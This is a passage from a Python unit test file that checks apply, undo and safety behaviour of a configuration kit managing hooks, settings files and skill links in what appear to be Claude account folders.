        self.assertEqual(after["hooks"], {"Stop": [json.loads(before)["hooks"]["Stop"][0], {"hooks": [{"type": "command", "command": "/added/later/by-the-owner.sh"}]}]}, "the hook that was there and the one added later stay")
        self.assertEqual(after["theme"], "made-up")
        self.assertFalse(any(os.path.lexists(self.personal / "skills" / name) for name in KIT.ESSENTIAL_SKILLS))
        again = KIT.undo_account(account)
        self.assertIsNone(again["journal"], "an undone apply is not undone twice")

    def test_undo_removes_a_settings_file_apply_created_only_when_nobody_changed_it(self):
        KIT.apply_account(self.kit, self.accounts["personal-2"])
        result = KIT.undo_account(self.accounts["personal-2"])
        self.assertTrue(result["file_removed"])
        self.assertFalse((self.personal2 / "settings.json").exists())
        KIT.apply_account(self.kit, self.accounts["personal-2"])
        settings = self.settings(self.accounts["personal-2"])
        settings["mine"] = 1
        (self.personal2 / "settings.json").write_text(json.dumps(settings, indent=2) + "\n")
        result = KIT.undo_account(self.accounts["personal-2"])
        self.assertFalse(result["file_removed"])
        self.assertEqual(self.settings(self.accounts["personal-2"]), {"mine": 1})

    def test_a_skill_link_that_was_replaced_after_apply_is_not_removed(self):
        KIT.apply_account(self.kit, self.accounts["personal"])
        link = self.personal / "skills" / "handoff"
        link.unlink()
        link.symlink_to(self.home / "somewhere-else")
        result = KIT.undo_account(self.accounts["personal"])
        self.assertNotIn("handoff", result["skills_removed"])
        self.assertTrue(os.path.islink(link))

    def test_undo_without_a_go_does_nothing_and_without_an_apply_says_so(self):
        KIT.apply_account(self.kit, self.accounts["personal"])
        before = snapshot(self.home)
        code, out, _err = self.run_cli("undo", "--account", "personal")
        self.assertEqual(code, 0)
        self.assertIn("needs --go", out)
        self.assertEqual(snapshot(self.home), before)
        code, out, _err = self.run_cli("undo", "--account", "work", "--go")
        self.assertIn("Nothing to undo", out)

    def test_a_pre_existing_hooks_key_is_kept_when_everything_added_is_removed(self):
        folder = self.config(".claude-empty-hooks", {"model": "made-up-model", "hooks": {}})
        account = Account("empty", folder, "personal")
        KIT.apply_account(self.kit, account)
        KIT.undo_account(account)
        self.assertEqual(json.loads((folder / "settings.json").read_text()), {"model": "made-up-model", "hooks": {}})


class SettingsShapeTests(KitCase):
    def setUp(self):
        super().setUp()
        self.kit = self.kit_from_reference()

    def test_a_settings_file_that_is_a_link_is_never_rewritten(self):
        real = self.root / "real-settings.json"
        real.write_text(json.dumps({"hooks": {}}))
        (self.personal2 / "settings.json").symlink_to(real)
        plan = KIT.plan_account(self.kit, self.accounts["personal-2"])
        self.assertEqual(plan["hook_adds"], [])
        self.assertTrue(any("is a link" in problem for problem in plan["problems"]))
        states = {entry["id"]: entry["state"] for entry in plan["hooks"]}
        self.assertEqual(set(states.values()), {"blocked"}, "an add that is held back is blocked, never missing")
        found = KIT.summary(self.kit, self.accounts["personal-2"])
        self.assertEqual(found["missing"], [item["name"] for item in self.kit["skills"]], "only the skill links can still be added")
        self.assertEqual(sorted(found["blocked"]), sorted(item["id"] for item in self.kit["hooks"]))
        self.save_kit(self.kit)
        self.assertEqual(self.run_cli("check", "--account", "personal-2")[0], 1, "blocked is a gap")
        before = real.read_text()
        KIT.apply_account(self.kit, self.accounts["personal-2"])
        self.assertEqual(real.read_text(), before)

    def test_a_settings_file_that_is_not_an_object_with_hooks_is_left_alone_without_quoting_it(self):
        (self.personal2 / "settings.json").write_text("{broken: " + CANARY)
        with self.assertRaises(KIT.KitError) as caught:
            KIT.plan_account(self.kit, self.accounts["personal-2"])
        self.assertNotIn(CANARY, str(caught.exception))
        (self.personal2 / "settings.json").write_text(json.dumps({"hooks": [1, 2]}))
        with self.assertRaisesRegex(KIT.KitError, "not an object"):
            KIT.plan_account(self.kit, self.accounts["personal-2"])

    def test_a_file_whose_spacing_a_round_trip_changes_says_so_before_apply(self):
        (self.personal2 / "settings.json").write_text('{"model":"made-up-model","hooks":{}}\n')
        plan = KIT.plan_account(self.kit, self.accounts["personal-2"])
        self.assertTrue(any("spacing is normalised" in note for note in plan["notes"]))
        KIT.apply_account(self.kit, self.accounts["personal-2"])
        self.assertEqual(list(self.settings(self.accounts["personal-2"]))[:1], ["model"])

    def test_a_folder_that_is_not_there_is_refused_by_name(self):
        with self.assertRaisesRegex(KIT.KitError, "is not there"):
            KIT.plan_account(self.kit, Account("ghost", self.home / ".claude-ghost", "personal"))


if __name__ == "__main__":
    unittest.main()
